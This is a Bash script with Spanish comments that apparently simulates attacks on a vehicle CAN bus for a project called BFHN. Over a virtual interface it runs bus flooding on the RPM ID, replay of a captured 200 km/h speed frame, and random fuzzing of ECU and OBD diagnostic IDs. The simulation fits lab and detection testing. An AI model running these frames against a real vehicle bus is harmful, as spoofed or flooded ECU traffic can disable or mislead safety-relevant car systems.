#!/bin/bash
# Simulador de Ataques CAN - Proyect BFHN - Fase 2
# Yerik - 2026
#
# Uso: sudo ./simulador_ataques.sh [flooding|replay|fuzzing]
# Sin argumento: ejecuta los tres ataques en secuencia

INTERFACE="vcan0"
DURACION=10  # segundos por ataque

asegurar_vcan() {
    sudo modprobe vcan 2>/dev/null
    sudo ip link add dev $INTERFACE type vcan 2>/dev/null
    sudo ip link set up $INTERFACE 2>/dev/null
}

# --- ATAQUE 1: BUS FLOODING ---
# Inunda el bus con cientos de mensajes por segundo en el ID de RPM
# Objetivo: saturar el bus y provocar DoS en ECUs receptoras
ataque_flooding() {
    echo ""
    echo "========================================"
    echo " [ATAQUE] BUS FLOODING - ID 0x100 (RPM)"
    echo " Duracion: ${DURACION}s"
    echo "========================================"
    INICIO=$(date +%s)
    CONTADOR=0
    while [ $(( $(date +%s) - INICIO )) -lt $DURACION ]; do
        cansend $INTERFACE 100#FF00000000000000
        CONTADOR=$((CONTADOR + 1))
    done
    echo " Mensajes enviados: $CONTADOR en ${DURACION}s"
    echo " Tasa: $(( CONTADOR / DURACION )) msg/s"
}

# --- ATAQUE 2: REPLAY ATTACK ---
# Repite un payload capturado (velocidad=200 km/h) de forma continua
# Objetivo: inyectar un valor pasado para engañar al sistema
ataque_replay() {
    echo ""
    echo "========================================"
    echo " [ATAQUE] REPLAY ATTACK - ID 0x200 (Velocidad)"
    echo " Payload: 0xC8 = 200 km/h (valor capturado)"
    echo " Duracion: ${DURACION}s"
    echo "========================================"
    INICIO=$(date +%s)
    while [ $(( $(date +%s) - INICIO )) -lt $DURACION ]; do
        cansend $INTERFACE 200#C800000000000000
        sleep 0.1
    done
    echo " Replay completado."
}

# --- ATAQUE 3: FUZZING ---
# Envía payloads aleatorios en IDs conocidos y desconocidos
# Objetivo: provocar comportamientos inesperados en ECUs
ataque_fuzzing() {
    echo ""
    echo "========================================"
    echo " [ATAQUE] FUZZING - IDs aleatorios"
    echo " Duracion: ${DURACION}s"
    echo "========================================"
    IDS=("100" "200" "300" "400" "500" "7DF" "7E0" "7E8")
    INICIO=$(date +%s)
    CONTADOR=0
    while [ $(( $(date +%s) - INICIO )) -lt $DURACION ]; do
        # Seleccionar ID aleatorio
        ID=${IDS[$((RANDOM % ${#IDS[@]}))]}
        # Generar 8 bytes aleatorios en hex
        PAYLOAD=$(printf "%02X%02X%02X%02X%02X%02X%02X%02X" \
            $((RANDOM % 256)) $((RANDOM % 256)) $((RANDOM % 256)) $((RANDOM % 256)) \
            $((RANDOM % 256)) $((RANDOM % 256)) $((RANDOM % 256)) $((RANDOM % 256)))
        cansend $INTERFACE "${ID}#${PAYLOAD}"
        CONTADOR=$((CONTADOR + 1))
        sleep 0.05
    done
    echo " Paquetes fuzzing enviados: $CONTADOR"
}

# --- MAIN ---
asegurar_vcan

echo "╔══════════════════════════════════════╗"
echo "║  SIMULADOR DE ATAQUES CAN - BFHN     ║"
echo "║  Fase 2 | Interface: $INTERFACE         ║"
echo "╚══════════════════════════════════════╝"

case "$1" in
    flooding) ataque_flooding ;;
    replay)   ataque_replay   ;;
    fuzzing)  ataque_fuzzing  ;;
    *)
        echo " Sin argumento: ejecutando los 3 ataques en secuencia..."
        ataque_flooding
        sleep 2
        ataque_replay
        sleep 2
        ataque_fuzzing
        ;;
esac

echo ""
echo "[FIN] Simulacion de ataques completada."
